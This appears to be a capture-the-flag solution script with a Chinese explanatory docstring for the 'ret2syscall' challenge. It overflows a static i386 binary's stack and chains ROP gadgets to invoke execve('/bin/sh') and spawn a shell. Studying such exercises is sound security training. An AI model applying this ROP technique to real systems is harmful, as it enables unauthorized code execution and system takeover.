"""ret2syscall：没有 system()、也不允许 shellcode 时，用 ROP 拼出 execve 系统调用。

目标
    ret/rop（静态链接的 i386 程序，题目里的 ret2syscall）

要素
    checksec：NX on / no canary / no PIE，静态链接、地址固定；
    .rodata 里有一个 "/bin/sh"（0x080be408），但没有 system()。

利用思路
    x86 下 execve 的系统调用号与参数：
        eax = 11 (__NR_execve)
        ebx = addr("/bin/sh")
        ecx = 0        ; argv
        edx = 0        ; envp
        int 0x80
    程序里没有现成的赋值代码，于是用 ROPgadget 在 .text 里找出这四个 gadget，
    把「设置寄存器 -> 中断」按顺序铺在栈上，ret 之后一条条执行。

    gadget（已用 objdump 逐条确认）：
        0x080bb196  pop eax ; ret
        0x0806eb91  pop ecx ; pop ebx ; ret
        0x0806eb6a  pop edx ; ret
        0x08049421  int 0x80
    栈偏移同其他题：0x6c + 4 = 0x70。
"""

from __future__ import annotations

from pwn import flat

from ..common import finish, start

OFFSET = 0x70

POP_EAX = 0x080BB196
POP_ECX_POP_EBX = 0x0806EB91
POP_EDX = 0x0806EB6A
INT_0X80 = 0x08049421
BINSH = 0x080BE408

SYS_EXECVE = 11


def payload() -> bytes:
    return flat(
        b"A" * OFFSET,
        POP_EAX, SYS_EXECVE,          # eax = 11
        POP_ECX_POP_EBX, 0, BINSH,    # ecx = 0, ebx = "/bin/sh"
        POP_EDX, 0,                   # edx = 0
        INT_0X80,                     # 触发系统调用
    )


def main(commands: list[str] | None = None) -> None:
    io = start("rop")
    io.recvuntil(b"What do you plan to do?\n")
    io.sendline(payload())
    finish(io, commands)
